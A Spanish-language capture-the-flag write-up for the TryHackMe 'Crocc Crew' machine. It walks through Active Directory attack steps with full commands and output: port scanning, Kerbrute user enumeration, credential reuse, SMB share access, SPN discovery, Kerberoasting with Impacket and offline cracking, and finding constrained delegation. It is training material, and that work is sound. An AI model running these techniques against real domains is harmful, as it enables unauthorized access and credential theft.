### Introducción

En la máquina **Crocc Crew** aprenderemos y pondremos en práctica **técnicas de enumeración de Active Directory**, enfocándonos en identificar usuarios, servicios y configuraciones débiles dentro del dominio.

Durante el proceso de enumeración, se analizarán servicios clave como **LDAP y Kerberos**, lo que nos permitirá identificar **Service Principal Names (SPN)** asociados a cuentas de usuario. A partir de esta información, se aplicará la técnica de **Kerberoasting**, que consiste en solicitar tickets de servicio (TGS) para cuentas con SPNs configurados y luego intentar crackearlos de forma offline.

Una vez obtenidas credenciales válidas, se demostrará cómo es posible realizar **impersonación**, incluyendo escenarios donde se compromete una cuenta de alto privilegio como el **usuario administrator**, abusando de SPNs mal configurados.

Finalmente, se aplicará la técnica de **Pass-the-Ticket (PtT)**, aprovechando tickets Kerberos válidos para autenticarse en el dominio sin necesidad de la contraseña en texto plano, logrando así movimiento lateral y escalada de privilegios dentro del entorno de Active Directory.
﻿
﻿Crocc Crew attacks!

You have just gained initial access to a segmented part of the network and only found one device: a domain controller. It looks like it has already been hacked... can you figure out who did it?

![](https://assets.tryhackme.com/additional/imgur/qbQ85Im.png)

### 1. Enumeración

Comenzamos enumerando la máquina víctima en busca de **puertos abiertos** en el sistema, utilizando la herramienta **Nmap**, con el objetivo de identificar servicios expuestos y posibles vectores de ataque.

Nmap:

```bash
nmap -p- --open -Pn -n --min-rate 5000 -sS -vvv 10.64.136.123 -oN Scan
```

Salida:

```bash
1   │ # Nmap 7.95 scan initiated Fri Dec 12 14:02:43 2025 as: /usr/lib/nmap/nmap -p- --          open -Pn -n --min-rate 5000 -sS -vvv -oN Scan 10.64.136.123
2   │ Nmap scan report for 10.64.136.123
3   │ Host is up, received user-set (0.089s latency).
4   │ Scanned at 2025-12-12 14:02:43 EST for 40s
5   │ Not shown: 65514 filtered tcp ports (no-response)
6   │ Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
7   │ PORT      STATE SERVICE          REASON
8   │ 53/tcp    open  domain           syn-ack ttl 126
9   │ 80/tcp    open  http             syn-ack ttl 126
10  │ 88/tcp    open  kerberos-sec     syn-ack ttl 126
11  │ 135/tcp   open  msrpc            syn-ack ttl 126
12  │ 139/tcp   open  netbios-ssn      syn-ack ttl 126
13  │ 389/tcp   open  ldap             syn-ack ttl 126
14  │ 445/tcp   open  microsoft-ds     syn-ack ttl 126
15  │ 464/tcp   open  kpasswd5         syn-ack ttl 126
16  │ 593/tcp   open  http-rpc-epmap   syn-ack ttl 126
17  │ 636/tcp   open  ldapssl          syn-ack ttl 126
18  │ 3268/tcp  open  globalcatLDAP    syn-ack ttl 126
19  │ 3269/tcp  open  globalcatLDAPssl syn-ack ttl 126
20  │ 3389/tcp  open  ms-wbt-server    syn-ack ttl 126
21  │ 9389/tcp  open  adws             syn-ack ttl 126
22  │ 49666/tcp open  unknown          syn-ack ttl 126
23  │ 49669/tcp open  unknown          syn-ack ttl 126
24  │ 49670/tcp open  unknown          syn-ack ttl 126
25  │ 49671/tcp open  unknown          syn-ack ttl 126
26  │ 49676/tcp open  unknown          syn-ack ttl 126
27  │ 49703/tcp open  unknown          syn-ack ttl 126
28  │ 49714/tcp open  unknown          syn-ack ttl 126
29  │ 
30  │ Read data files from: /usr/share/nmap
31  │ # Nmap done at Fri Dec 12 14:03:23 2025 -- 1 IP address (1 host up) scanned in 39.68 seconds
```

Podemos ver que el sistema tiene **varios puertos abiertos**. A continuación, procederemos a **filtrarlos** para usar **scripts NSE de Nmap**, con el fin de realizar una enumeración más profunda de los servicios expuestos.

**filtramos**

```bash
batcat -l java port | sed -n "8,34p" | cut -d"/" -f1 | tr '\n' ',' | sed 's/,$//'

53,80,88,135,139,389,445,464,593,636,3268,3269,3389,9389,49666,49669,49670,49671,49676,49703,49714
```

**script NSE de nmap**

```bash
nmap -p53,80,88,135,139,389,445,464,593,636,3268,3269,3389,9389,49666,49669,49670,49671,49676,49703,49714 -Pn -n --min-rate 5000 -vvv -sVC 10.64.136.123 -oN Scan_NSE
```

**Salida**

```bash
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
80/tcp    open  http          syn-ack ttl 126 Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2025-12-12 19:22:46Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: COOCTUS.CORP0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: COOCTUS.CORP0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: COOCTUS
|   NetBIOS_Domain_Name: COOCTUS
|   NetBIOS_Computer_Name: DC
|   DNS_Domain_Name: COOCTUS.CORP
|   DNS_Computer_Name: DC.COOCTUS.CORP
|   Product_Version: 10.0.17763
|_  System_Time: 2025-12-12T19:23:35+00:00
| ssl-cert: Subject: commonName=DC.COOCTUS.CORP
| Issuer: commonName=DC.COOCTUS.CORP
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-12-11T19:01:35
| Not valid after:  2026-06-12T19:01:35
| MD5:   414a:f498:6551:37dd:fb0f:a4fd:9e11:d4ce
| SHA-1: a0fa:23a0:c989:e735:fbb0:3357:5663:936b:4360:3849
| -----BEGIN CERTIFICATE-----
| MIIC4jCCAcqgAwIBAgIQJIeRu7TDwYtBAu6Gi6XYyDANBgkqhkiG9w0BAQsFADAa
| MRgwFgYDVQQDEw9EQy5DT09DVFVTLkNPUlAwHhcNMjUxMjExMTkwMTM1WhcNMjYw
| NjEyMTkwMTM1WjAaMRgwFgYDVQQDEw9EQy5DT09DVFVTLkNPUlAwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDIb26MYPlvAJTlO8PZ525N8JUJfWsBVxdo
| f5a7Li24Tbur5gjA3n/pV0y2Dn+64pRPOyb408Wl9iLniywy1F9s1N/XktpO7sk7
| bEudoWTx5nUvVDBzpN+lBygaCoIwwUoRCW2dwXJNm2DdWD+9JCAG1Wk1F19it2fs
| Xm0uRGWWeQZykPK/MdDmxRA71o4DCr370QGmzCS42kTaCzVIRvIFzwiodgeZUwnM
| ju4tGbGdFFpsaINKqf44kvpywOSphtqwxfCfeH2YqNv/ssraVi/+dQQnWJPVeimv
| CXzDbp9X0PZ/UyoQT4E1Sl8kNt+I1Os3OciDVmSjMeix6HB/oJ5lAgMBAAGjJDAi
| MBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDANBgkqhkiG9w0BAQsF
| AAOCAQEAlLEgL9E9dfJyZsomJ8vKVRw2XuGAd+XkQIjI7rekIJEp3q/ST2R9hztN
| MkzHHiBI3YaWgDbTWxeoTcUo59F1sH2db5XOH8jpNaWg9ZaG4Kt7FmqdwWCwLNXH
| BEJ/cf434/zY0DEIezJThoR22TOLP68Ou4TMzeTsY+DjxBTsldqNiM5MabKd/3fh
| MBURz5AsI42LeZ+iyUC7akCkTY/qFbuTbU8xpWYMe0wRh8ItIlinBE4wtTbqu06x
| ugR4gJmvVUJ4eNH2VpGsCNyVon8iwWAZyK8Da6NDl2RLVJxRkx2Kjg4RpiWKTQ7P
| ioLIFIA4lxV3gy4BQ2XCJTUzNJlb/w==
|_-----END CERTIFICATE-----
|_ssl-date: 2025-12-12T19:24:15+00:00; -1s from scanner time.
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49666/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49670/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49671/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49676/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49703/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49714/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled and required
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 31305/tcp): CLEAN (Timeout)
|   Check 2 (port 53500/tcp): CLEAN (Timeout)
|   Check 3 (port 25210/udp): CLEAN (Timeout)
|   Check 4 (port 39062/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: -1s, deviation: 0s, median: -2s
| smb2-time: 
|   date: 2025-12-12T19:23:37
|_  start_date: N/A
```

Podemos ver que el **nombre de dominio** del entorno es `DNS_Domain_Name: COOCTUS.CORP`, y que el **nombre de dominio del host** corresponde a `DNS_Computer_Name: DC.COOCTUS.CORP`.

Ambos dominios son **críticos** para la correcta enumeración y posterior explotación de la máquina víctima, por lo que procedemos a **registrarlos en el archivo `/etc/hosts`** para asegurar una correcta resolución de nombres durante las siguientes fases del ataque.

```bash
nano /etc/hosts

   1   │ 127.0.0.1   localhost
   2   │ 127.0.1.1   kali
   3   │ 10.64.136.123  DC.COOCRUS.CORP COOCTUS.CORP
   4   │ # The following lines are desirable for IPv6 capable hosts
   5   │ ::1     localhost ip6-localhost ip6-loopback
   6   │ ff02::1 ip6-allnodes
   7   │ ff02::2 ip6-allrouters
```

### 1.2 Enumerando el puerto 80/HTTP

Procedemos a **enumerar los puertos identificados**, comenzando por el **puerto `80/HTTP`**, con el objetivo de analizar la **aplicación web** y detectar **posibles vectores de ataque**.

<img src="/budahacksecurity/uploads/md_images/croc/c1.png" style="max-width:100%; border-radius:8px;">

Al acceder al sitio web de **cooctus**, observamos un mensaje que indica que el sitio **fue hackeado por *crocc new***.

A continuación, procedemos a revisar el archivo **`robots.txt`**, ya que define las rutas que los motores de búsqueda pueden o no indexar, y en muchos casos revela **directorios interesantes** que pueden ser útiles durante la fase de enumeración.

<img src="/budahacksecurity/uploads/md_images/croc/c2.png" style="max-width:100%; border-radius:8px;">

Identificamos **dos archivos relevantes**: un **respaldo de la configuración de conexión a la base de datos**, `db-config.bak`, y un archivo sospechoso identificado como **`backdoor.php`**.

---

**db-config.bak**

```bash
<?php

$servername = "db.cooctus.corp";
$username = "C00ctusAdm1n";
$password = "B4dt0th3b0n3";

// Create connection $conn = new mysqli($servername, $username, $password);

// Check connection if ($conn->connect_error) {
die ("Connection Failed: " .$conn->connect_error);
}

echo "Connected Successfully";

?>
```

### **Análisis**

Podemos ver que el archivo `db-config.bak` corresponde a un **archivo de respaldo** que contiene una **configuración de conexión a un servidor de base de datos MySQL**.

El código define explícitamente:

* El **host** del servidor de base de datos (`db.cooctus.corp`)

* Un **usuario con privilegios administrativos**

* La **contraseña en texto plano**

La conexión se realiza usando la extensión **MySQLi (MySQL Improved)** de PHP, que es una interfaz estándar para interactuar con servidores **MySQL**.

---

**Conexión a la base de datos**

```bash
mysql -h db.cooctus.corp -u C00ctusAdm1n -p
Enter password: 

ERROR 2002 (HY000): Can't connect to server on 'db.cooctus.corp' (115)
```

Podemos ver que el error **2002 (HY000)** indica que no fue posible establecer una conexión de red con el servidor MySQL. Esto sugiere que el servicio de base de datos **no es accesible externamente**, ya sea porque:

* El servicio MySQL está **restringido a conexiones locales**

* El puerto **3306** está bloqueado por un **firewall**

* Existe una **segmentación de red** que limita el acceso únicamente al servidor web u otros sistemas internos

Como resultado, aunque se identificaron credenciales válidas, no fue posible acceder directamente al servidor de base de datos desde el sistema atacante.

---

**Backdoor.php**

<img src="/budahacksecurity/uploads/md_images/croc/c3.png" style="max-width:100%; border-radius:8px;">

Aunque el archivo `backdoor.php` parece ofrecer una consola de comandos, las pruebas realizadas muestran que **no es posible ejecutar comandos del sistema**, lo cual limita significativamente su impacto desde el punto de vista de una explotación directa. Ante esto, decidimos continuar enumerando otros servicios y puertos en busca de vectores de ataque adicionales.

---

### 1.3 Enumeración de usuarios con Kerbrute

Después de varias horas de enumeración, fue posible identificar usuarios de **Active Directory** utilizando la herramienta **Kerbrute**. Esto fue posible porque el **puerto 88/TCP (Kerberos)** estaba abierto en el sistema objetivo.

La presencia de este puerto indica que el dominio usa **Kerberos como mecanismo de autenticación principal**, lo que permitió enumerar usuarios válidos mediante solicitudes de autenticación basadas en tickets. Para este proceso, se utilizó un **diccionario de nombres de usuario de SecLists**, específicamente **`xato-net-10-million-usernames.txt`**

**Kerbrute**

```bash
❯ kerbrute userenum -d COOCTUS.CORP --dc 10.64.136.123 /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt -t 50 -v -o user.txt
```

```
    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: v1.0.3 (9dad6e1) - 12/12/25 - Ronnie Flathers @ropnop

2025/12/12 17:33:34 >  Using KDC(s):
2025/12/12 17:33:34 >  	10.66.190.61:88
2025/12/12 16:33:44 >  [+] VALID USERNAME:	david@COOCTUS.CORP
2025/12/12 16:33:44 >  [+] VALID USERNAME:	steve@COOCTUS.CORP
2025/12/12 16:33:44 >  [+] VALID USERNAME:	mark@COOCTUS.CORP
2025/12/12 16:33:44 >  [+] VALID USERNAME:	jeff@COOCTUS.CORP
2025/12/12 16:33:44 >  [+] VALID USERNAME:	kevin@COOCTUS.CORP
2025/12/12 16:33:44 >  [+] VALID USERNAME:	howard@COOCTUS.CORP
2025/12/12 16:33:45 >  [+] VALID USERNAME:	David@COOCTUS.CORP
2025/12/12 16:33:45 >  [+] VALID USERNAME:	Steve@COOCTUS.CORP
2025/12/12 16:33:45 >  [+] VALID USERNAME:	ben@COOCTUS.CORP
2025/12/12 16:33:45 >  [+] VALID USERNAME:	karen@COOCTUS.CORP
2025/12/12 16:33:46 >  [+] VALID USERNAME:	evan@COOCTUS.CORP
2025/12/12 16:33:47 >  [+] VALID USERNAME:	Mark@COOCTUS.CORP
2025/12/12 16:33:48 >  [+] VALID USERNAME:	administrator@COOCTUS.CORP
2025/12/12 16:33:48 >  [+] VALID USERNAME:	Howard@COOCTUS.CORP
2025/12/12 16:33:48 >  [+] VALID USERNAME:	Kevin@COOCTUS.CORP
2025/12/12 16:33:48 >  [+] VALID USERNAME:	jon@COOCTUS.CORP
2025/12/12 16:33:48 >  [+] VALID USERNAME:	STEVE@COOCTUS.CORP
2025/12/12 16:33:50 >  [+] VALID USERNAME:	Jeff@COOCTUS.CORP
2025/12/12 16:33:52 >  [+] VALID USERNAME:	DAVID@COOCTUS.CORP
2025/12/12 16:33:54 >  [+] VALID USERNAME:	Karen@COOCTUS.CORP
2025/12/12 16:33:59 >  [+] VALID USERNAME:	MARK@COOCTUS.CORP
2025/12/12 16:34:00 >  [+] VALID USERNAME:	JEFF@COOCTUS.CORP
2025/12/12 16:34:08 >  [+] VALID USERNAME:	Jon@COOCTUS.CORP
2025/12/12 16:34:10 >  [+] VALID USERNAME:	KEVIN@COOCTUS.CORP
2025/12/12 16:34:10 >  [+] VALID USERNAME:	Ben@COOCTUS.CORP
2025/12/12 16:34:14 >  [+] VALID USERNAME:	Administrator@COOCTUS.CORP
2025/12/12 16:34:25 >  [+] VALID USERNAME:	HOWARD@COOCTUS.CORP
2025/12/12 16:34:25 >  [+] VALID USERNAME:	BEN@COOCTUS.CORP
2025/12/12 16:34:44 >  [+] VALID USERNAME:	Evan@COOCTUS.CORP
2025/12/12 16:34:46 >  [+] VALID USERNAME:	spooks@COOCTUS.CORP
2025/12/12 16:34:55 >  [+] VALID USERNAME:	JON@COOCTUS.CORP
2025/12/12 16:35:36 >  [+] VALID USERNAME:	fawaz@COOCTUS.CORP
2025/12/12 16:35:47 >  [+] VALID USERNAME:	visitor@COOCTUS.CORP
2025/12/12 16:36:20 >  [+] VALID USERNAME:	KAREN@COOCTUS.CORP
2025/12/12 16:36:43 >  [+] VALID USERNAME:	pars@COOCTUS.CORP
2025/12/12 16:40:30 >  [+] VALID USERNAME:	EVAN@COOCTUS.CORP
```

```
batcat -l java user.txt | grep "VALID USERNAME" | cut -d":" -f4 > user_valid.txt

	david@COOCTUS.CORP
	steve@COOCTUS.CORP
	mark@COOCTUS.CORP
	jeff@COOCTUS.CORP
	kevin@COOCTUS.CORP
	howard@COOCTUS.CORP
	David@COOCTUS.CORP
	Steve@COOCTUS.CORP
	ben@COOCTUS.CORP
	karen@COOCTUS.CORP
	evan@COOCTUS.CORP
	Mark@COOCTUS.CORP
	administrator@COOCTUS.CORP
	Howard@COOCTUS.CORP
	Kevin@COOCTUS.CORP
	jon@COOCTUS.CORP
	STEVE@COOCTUS.CORP
	Jeff@COOCTUS.CORP
	DAVID@COOCTUS.CORP
	Karen@COOCTUS.CORP
	MARK@COOCTUS.CORP
	JEFF@COOCTUS.CORP
	Jon@COOCTUS.CORP
	KEVIN@COOCTUS.CORP
	Ben@COOCTUS.CORP
	Administrator@COOCTUS.CORP
	HOWARD@COOCTUS.CORP
	BEN@COOCTUS.CORP
	Evan@COOCTUS.CORP
	spooks@COOCTUS.CORP
	JON@COOCTUS.CORP
	fawaz@COOCTUS.CORP
	visitor@COOCTUS.CORP
	KAREN@COOCTUS.CORP
	pars@COOCTUS.CORP
	EVAN@COOCTUS.CORP

```

Ahora que tenemos una lista de usuarios válidos de **Active Directory**, procedemos a aplicar la técnica de **password spraying**, pero no funcionó.

---

Posteriormente, intentamos establecer una **conexión RDP sin proporcionar credenciales** con el objetivo de identificar posibles **fugas de información** o configuraciones inseguras del servicio.

Para esto, utilizamos la herramienta **rdesktop**, que puede revelar información relevante durante el proceso de autenticación, incluso si la conexión no es exitosa.

```bash
rdesktop -f -u "" 10.66.190.61
```

<img src="/budahacksecurity/uploads/md_images/croc/c4.png" style="max-width:100%; border-radius:8px;">

Durante la conexión RDP no autenticada, fue posible ver en el fondo del sistema una **etiqueta informativa** que contenía el texto **`Visitor GuestLogin!`**.

Considerando que durante la **fase de enumeración de usuarios** se había identificado una cuenta llamada **`visitor`**, formulamos la hipótesis de que el texto observado podría corresponder a una **contraseña reutilizada o débil** asociada a ese usuario.

Para verificarlo, probamos las credenciales usando **CrackMapExec**.

```
crackmapexec smb 10.66.190.61 -u visitor -p 'GuestLogin!' 

SMB         10.66.190.61    445    DC               [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC) (domain:COOCTUS.CORP) (signing:True) (SMBv1:False)
SMB         10.66.190.61    445    DC               [+] COOCTUS.CORP\visitor:GuestLogin! 
```

Ahora que tenemos acceso válido como usuario **`visitor`**, procedemos a **enumerar los recursos compartidos (SMB shares)** disponibles en el sistema objetivo.

```

 smbmap -H 10.66.190.61 -u visitor -p 'GuestLogin!'

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 1 authenticated session(s)                                                      
                                                                                                                             
[+] IP: 10.66.190.61:445	Name: DC.COOCTUS.CORP     	Status: Authenticated
	Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	ADMIN$                                            	NO ACCESS	Remote Admin
	C$                                                	NO ACCESS	Default share
	Home                                              	READ ONLY	
	IPC$                                              	READ ONLY	Remote IPC
	NETLOGON                                          	READ ONLY	Logon server share 
	SYSVOL                                            	READ ONLY	Logon server share 
```

Al enumerar los recursos compartidos con **`smbmap`**, identificamos que el usuario **`visitor`** tiene acceso a una carpeta compartida llamada **`Home`**.
Como el acceso está permitido, procedemos a **verificar el contenido de ese recurso compartido** para identificar archivos o directorios de interés.

```bash

smbmap -H 10.66.190.61 -u visitor -p 'GuestLogin!' -r "Home"

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 1 authenticated session(s)                                                          
                                                                                                                             
[+] IP: 10.66.190.61:445	Name: DC.COOCTUS.CORP     	Status: Authenticated
	Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	ADMIN$                                            	NO ACCESS	Remote Admin
	C$                                                	NO ACCESS	Default share
	Home                                              	READ ONLY	
	./Home
	dr--r--r--                0 Tue Jun  8 14:42:53 2021	.
	dr--r--r--                0 Tue Jun  8 14:42:53 2021	..
	fr--r--r--               17 Tue Jun  8 14:41:45 2021	user.txt
	IPC$                                              	READ ONLY	Remote IPC
	NETLOGON                                          	READ ONLY	Logon server share 
	SYSVOL                                            	READ ONLY	Logon server share 
```

Durante la enumeración del recurso compartido **`Home`**, identificamos el archivo **`user.txt`**, que podría contener información sensible o una flag del sistema.
Para acceder a este archivo, nos autenticamos usando **`smbclient`** con las credenciales válidas del usuario **`visitor`**.

```bash
smbclient //10.66.190.61/Home -U visitor
Password for [WORKGROUP\visitor]:
Try "help" to get a list of possible commands.
smb: \> get user.txt 
getting file \user.txt of size 17 as user.txt (0.0 KiloBytes/sec) (average 0.0 KiloBytes/sec)
```

Encontramos la primera flag --> THM{Gu3st_Pl3as3}

---

### 1.4 Enumeración de usuarios privilegiados

Con las credenciales válidas del usuario **`visitor`**, utilizamos la herramienta **`windapsearch`** para enumerar **usuarios privilegiados dentro del dominio**.

```bash

./windapsearch.py --dc-ip 10.66.190.61 -u visitor@COOCTUS.CORP -p GuestLogin! -PU 
[+] Using Domain Controller at: 10.66.190.61
[+] Getting defaultNamingContext from Root DSE
[+]	Found: DC=COOCTUS,DC=CORP
[+] Attempting bind
[+]	...success! Binded as: 
[+]	u:COOCTUS\Visitor
[+] Attempting to enumerate all AD privileged users
[+] Using DN: CN=Domain Admins,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 3 nested users for group Domain Admins:

cn: Administrator

cn: Mark
userPrincipalName: mark@COOCTUS.CORP

cn: Jeff
userPrincipalName: Jeff@COOCTUS.CORP

[+] Using DN: CN=Domain-Admins,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Domain-Admins:

[+] Using DN: CN=Domain Administrators,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Domain Administrators:

[+] Using DN: CN=Domain-Administrators,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Domain-Administrators:

[+] Using DN: CN=Domänen Admins,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Domänen Admins:

[+] Using DN: CN=Domänen-Admins,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Domänen-Admins:

[+] Using DN: CN=Domain Admins,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 3 nested users for group Domain Admins:

cn: Administrator

cn: Mark
userPrincipalName: mark@COOCTUS.CORP

cn: Jeff
userPrincipalName: Jeff@COOCTUS.CORP

[+] Using DN: CN=Domain-Admins,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Domain-Admins:

[+] Using DN: CN=Domänen Administratoren,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Domänen Administratoren:

[+] Using DN: CN=Domänen-Administratoren,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Domänen-Administratoren:

[+] Using DN: CN=Administrators,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Administrators:

[+] Using DN: CN=Enterprise Admins,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 5 nested users for group Enterprise Admins:

cn: Administrator

cn: Spooks
userPrincipalName: Spooks@COOCTUS.CORP

cn: Steve
userPrincipalName: Steve@COOCTUS.CORP

cn: Howard
userPrincipalName: Howard@COOCTUS.CORP

cn: admCroccCrew
userPrincipalName: admCroccCrew@COOCTUS.CORP

[+] Using DN: CN=Schema Admins,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 1 nested users for group Schema Admins:

cn: Administrator

[+] Using DN: CN=Account Operators,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Account Operators:

[+] Using DN: CN=Backup Operators,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Backup Operators:

[+] Using DN: CN=Server Management,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Server Management:

[+] Using DN: CN=Konten-Operatoren,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Konten-Operatoren:

[+] Using DN: CN=Sicherungs-Operatoren,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Sicherungs-Operatoren:

[+] Using DN: CN=Server-Operatoren,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Server-Operatoren:

[+] Using DN: CN=Schema-Admins,CN=Users,DC=COOCTUS,DC=CORP
[+]	Found 0 nested users for group Schema-Admins:


[*] Bye!
                                                                              

```

Durante la enumeración de usuarios privilegiados vía LDAP, identificamos la cuenta:

```bash
cn: admCroccCrew userPrincipalName: admCroccCrew@COOCTUS.CORP
```

Esta cuenta forma parte del grupo **Enterprise Admins**, lo que le otorga **privilegios máximos a nivel de dominio y de bosque**.

---

### **Búsqueda de SPN**

Usando la herramienta *windapsearch* con la opción `--user-spns`, identificamos que solo la cuenta **password-reset**, ubicada en la OU *Service-Accounts*, tiene configurado un *Service Principal Name (SPN)*. Este hallazgo confirma que esta cuenta de servicio es vulnerable a ataques de **Kerberoasting**, especialmente considerando que su contraseña no expira, lo que la convierte en un objetivo crítico para la obtención de credenciales y una posible escalada de privilegios dentro del dominio.

```bash
./windapsearch.py --dc-ip 10.66.190.61 -u visitor@COOCTUS.CORP -p GuestLogin! --user-spns

[+] Using Domain Controller at: 10.66.190.61
[+] Getting defaultNamingContext from Root DSE
[+]	Found: DC=COOCTUS,DC=CORP
[+] Attempting bind
[+]	...success! Binded as: 
[+]	u:COOCTUS\Visitor
[+] Attempting to enumerate all User objects with SPNs
[+]	Found 1 Users with SPNs:

CN=reset,OU=Service-Accounts,DC=COOCTUS,DC=CORP
```

Una vez confirmado que la cuenta **password-reset** tiene configurado un *Service Principal Name (SPN)*, utilizamos la herramienta **GetUserSPNs.py** de *Impacket* para solicitar el ticket Kerberos asociado y obtener el hash necesario para realizar un ataque de Kerberoasting.

```bash
python3 /usr/share/doc/python3-impacket/examples/GetUserSPNs.py COOCTUS.CORP/visitor:GuestLogin! -dc-ip 10.65.146.94 -request
```

<img src="/budahacksecurity/uploads/md_images/croc/c5.png" style="max-width:100%; border-radius:8px;">

Con el hash Kerberos obtenido, utilizamos **John the Ripper** para crackear la contraseña de la cuenta **password-reset**, aprovechando que el proceso se realiza de forma offline sin generar tráfico adicional en el dominio.

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt 

Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 3 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
resetpassword    (?)     
```

### **Delegación de Kerberos identificada previamente**

Previamente, durante la enumeración LDAP usando la herramienta **ldapsearch**, identificamos que la cuenta **oakley** tiene configurada delegación restringida de Kerberos a través del atributo *msDS-AllowedToDelegateTo*.

Esta configuración indica que la cuenta **oakley** está autorizada a impersonar a otros usuarios, incluyendo usuarios privilegiados como administradores, al solicitar tickets Kerberos (*TGS*) para servicios específicos en el controlador de dominio.

```bash
grep -i "msDS-AllowedToDelegateTo" crocc.txt                                                       
msDS-AllowedToDelegateTo: oakley/DC.COOCTUS.CORP/COOCTUS.CORP
msDS-AllowedToDelegateTo: oakley/DC.COOCTUS.CORP
msDS-AllowedToDelegateTo: oakley/DC
msDS-AllowedToDelegateTo: oakley/DC.COOCTUS.CORP/COOCTUS
